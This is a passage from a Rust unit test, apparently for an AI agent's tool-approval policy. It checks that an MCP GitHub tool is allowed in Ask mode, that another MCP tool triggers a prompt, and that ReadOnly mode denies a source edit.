        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &mcp_github),
            PolicyDecision::Allow
        );
        assert_eq!(
            policy.evaluate(ApprovalMode::Ask, &mcp_other),
            PolicyDecision::Prompt
        );
        // ReadOnly ceiling still outranks allow_tools.
        assert_eq!(
            policy.evaluate(ApprovalMode::ReadOnly, &edit_src),
            PolicyDecision::Deny
        );
    }
}
